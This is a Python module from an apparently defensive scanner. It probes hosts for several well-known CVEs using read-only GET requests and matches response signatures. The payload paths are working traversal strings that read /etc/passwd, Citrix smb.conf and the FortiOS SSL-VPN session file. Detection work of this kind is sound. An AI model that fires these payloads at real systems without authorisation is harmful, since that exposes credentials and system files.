# ============================================================
# modules/cve_probe_scanner.py — Known-CVE detection probes
# Maps to: OWASP WSTG-CONF / WSTG-INPV, CWE-22 et al.
# ============================================================
#
# Curated, read-only detection for high-profile CVEs (CISA KEV regulars).
# Every probe is a benign GET confirming a vulnerability *indicator* via a
# response signature. Active RCE / code-eval variants are NOT implemented.
#
# curl --path-as-is required so ../ and ..; sequences are not normalised away.
# Probes run concurrently per host for speed.
# ============================================================

from __future__ import annotations

import asyncio
import logging
import re

from core.config import ScanConfig
from core.models import Vulnerability
from core.tool_runner import run_tool

log = logging.getLogger("redscanner")

_CVE_CHECKS: list[dict] = [
    {
        "cve": "CVE-2021-41773",
        "cwe": "CWE-22",
        "name": "Apache HTTP Server 2.4.49/2.4.50 path traversal",
        "severity": "high",
        "cvss": 7.5,
        "paths": [
            "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
            "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd",
        ],
        "match": r"root:.*:0:0:",
        "remediation": "Upgrade Apache httpd to 2.4.51+. If mod_cgi is enabled this traversal is also RCE.",
    },
    {
        "cve": "CVE-2019-19781",
        "cwe": "CWE-22",
        "name": "Citrix ADC / Gateway directory traversal",
        "severity": "critical",
        "cvss": 9.8,
        "paths": ["/vpn/../vpns/cfg/smb.conf"],
        "match": r"\[global\]",
        "require_status": 200,
        "remediation": "Apply Citrix's CTX267027 fix / upgrade the ADC/Gateway build. Traversal here is a known RCE chain.",
    },
    {
        "cve": "CVE-2020-5902",
        "cwe": "CWE-22",
        "name": "F5 BIG-IP TMUI authenticated-bypass file read",
        "severity": "critical",
        "cvss": 9.8,
        "paths": [
            "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd",
            "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/f5-release",
        ],
        "match": r"root:.*:0:0:|BIG-IP release [\d.]+",
        "remediation": "Upgrade BIG-IP to a fixed version and restrict TMUI to the management network. The ..; bypass also enables RCE.",
    },
    {
        "cve": "CVE-2018-13379",
        "cwe": "CWE-22",
        "name": "Fortinet FortiOS SSL-VPN credentials disclosure",
        "severity": "critical",
        "cvss": 9.8,
        "paths": ["/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"],
        "match": r"var fgt_lang\s*=",
        "remediation": "Upgrade FortiOS and rotate all VPN credentials — this file leaks active session usernames/passwords.",
    },
    {
        "cve": "CVE-2019-11510",
        "cwe": "CWE-22",
        "name": "Pulse Secure VPN arbitrary file read",
        "severity": "critical",
        "cvss": 10.0,
        "paths": [
            "/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/",
        ],
        "match": r"root:.*:0:0:",
        "remediation": "Upgrade Pulse Secure / Ivanti to a fixed build and rotate any credentials that may have been exposed.",
    },
    {
        "cve": "CVE-2017-9841",
        "cwe": "CWE-94",
        "name": "PHPUnit eval-stdin.php exposed (manual RCE confirmation)",
        "severity": "medium",
        "cvss": 5.3,
        "paths": [
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/vendor/phpunit/src/Util/PHP/eval-stdin.php",
        ],
        "match": None,
        "require_status": 200,
        "exposure_only": True,
        "remediation": "Remove phpunit from the web root / production dependencies; it must never be web-reachable.",
    },
    {
        "cve": "",
        "cwe": "CWE-200",
        "name": "Spring Boot Actuator /env (or similar) exposed unauthenticated",
        "severity": "high",
        "cvss": 7.5,
        "paths": ["/actuator/env", "/env", "/actuator/heapdump"],
        "match": r"(\"propertySources\"|spring\.|JAVA_HOME|HEAPDUMP)",
        "require_status": 200,
        "vuln_type": "actuator_env_exposed",
        "remediation": "Disable or authenticate Actuator endpoints in production; never expose /env or /heapdump publicly.",
    },
]

_CONCURRENCY = 8


class CVEProbeScanner:
    """Read-only detection probes for a curated set of known CVEs."""

    def __init__(self, config: ScanConfig):
        self.config = config

    async def run(self, targets: list[str]) -> list[Vulnerability]:
        seen: set[str] = set()
        bases: list[str] = []
        for target in targets:
            base = target if target.startswith("http") else f"http://{target}"
            base = base.rstrip("/")
            if base in seen:
                continue
            seen.add(base)
            bases.append(base)

        vulns: list[Vulnerability] = []
        for base in bases:
            vulns.extend(await self._probe_host(base))
        log.info("CVE probe scanner reported %s findings", len(vulns))
        return vulns

    async def _probe_host(self, base: str) -> list[Vulnerability]:
        sem = asyncio.Semaphore(_CONCURRENCY)

        async def _one(check: dict) -> Vulnerability | None:
            async with sem:
                return await self._run_check(base, check)

        results = await asyncio.gather(*[_one(c) for c in _CVE_CHECKS], return_exceptions=True)
        vulns: list[Vulnerability] = []
        for r in results:
            if isinstance(r, Exception) or r is None:
                continue
            vulns.append(r)
        return vulns

    async def _run_check(self, base: str, check: dict) -> Vulnerability | None:
        pattern = re.compile(check["match"]) if check.get("match") else None
        for path in check["paths"]:
            status, body = await self._fetch(f"{base}{path}")
            if status is None:
                continue

            req_status = check.get("require_status")
            if req_status is not None and status != req_status:
                continue

            if check.get("exposure_only"):
                if status == 200 and not _looks_like_catchall(body):
                    return self._finding(base, path, check, status,
                                         f"GET {path} → HTTP {status} (endpoint reachable)")
                continue

            if pattern is not None and pattern.search(body):
                snippet = _first_match_snippet(pattern, body)
                return self._finding(base, path, check, status,
                                     f"GET {path} → HTTP {status}; matched '{snippet}'")
        return None

    def _finding(self, base: str, path: str, check: dict, status: int, evidence: str) -> Vulnerability:
        exposure = check.get("exposure_only", False)
        cve = check.get("cve") or ""
        label = f"{check['name']}" + (f" ({cve})" if cve else "")
        desc = (
            f"{label}. "
            + ("The vulnerable endpoint is reachable; confirm exploitability manually with "
               "the target's authorization before reporting as RCE."
               if exposure else
               "An unauthenticated request returned the expected vulnerable-system signature, "
               "confirming the target is affected.")
        )
        if check.get("vuln_type"):
            vtype = check["vuln_type"]
        elif cve:
            vtype = f"cve_probe_{cve.lower().replace('-', '_')}"
        else:
            vtype = "cve_probe_indicator"
        cve_id = cve if re.match(r"^CVE-\d{4}-\d+$", cve) else None
        return Vulnerability(
            vuln_type=vtype,
            severity=check["severity"],
            url=f"{base}{path}",
            parameter=None,
            payload=path,
            description=desc,
            remediation=check["remediation"],
            evidence=evidence,
            tool="cve_probe_scanner",
            cve_id=cve_id,
            cwe_id=check["cwe"],
            cvss_score=check["cvss"],
        )

    async def _fetch(self, url: str) -> tuple[int | None, str]:
        t = min(self.config.timeout, 12)
        result = await run_tool(
            ["curl", "-s", "-i", "--path-as-is", "-A", "Mozilla/5.0",
             "--max-time", str(t), url],
            timeout=t + 5,
            quiet=True,
        )
        out = result.get("stdout") or ""
        if not out:
            return None, ""
        head, _, body = out.partition("\r\n\r\n")
        if not body and "\n\n" in out:
            head, _, body = out.partition("\n\n")
        status: int | None = None
        for line in head.splitlines():
            s = line.strip()
            if s.upper().startswith("HTTP/"):
                parts = s.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    status = int(parts[1])
        return status, body


def _looks_like_catchall(body: str) -> bool:
    low = body.lower()
    return any(m in low for m in ("not found", "404", "<!doctype html", "page not found")) and len(body) > 200


def _first_match_snippet(pattern: re.Pattern, body: str, width: int = 60) -> str:
    m = pattern.search(body)
    if not m:
        return ""
    text = m.group(0)
    return (text[:width] + "…") if len(text) > width else text
